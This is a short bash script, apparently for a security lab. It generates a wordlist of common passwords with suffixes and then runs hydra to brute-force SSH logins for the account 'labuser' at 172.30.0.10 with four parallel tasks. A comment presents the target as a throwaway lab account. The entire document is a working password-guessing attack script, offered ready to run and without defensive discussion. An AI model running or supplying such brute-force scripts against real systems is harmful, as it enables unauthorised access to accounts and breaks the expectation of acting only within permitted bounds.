#!/bin/bash
# 2015-era: SSH password guessing against the throwaway lab account with a tiny wordlist, 4 parallel tasks.
python3 - > /tmp/words.txt <<'EOF'
base = ["password", "123456", "admin", "letmein", "qwerty", "welcome", "monkey", "dragon", "root", "toor",
        "labuser", "changeme", "secret", "passw0rd", "iloveyou", "summer", "winter", "football", "master", "shadow"]
for w in base:
    for suffix in ["", "1", "123", "!", "2015"]:
        print(w + suffix)
EOF
hydra -l labuser -P /tmp/words.txt -t 4 -I -q ssh://172.30.0.10 || true
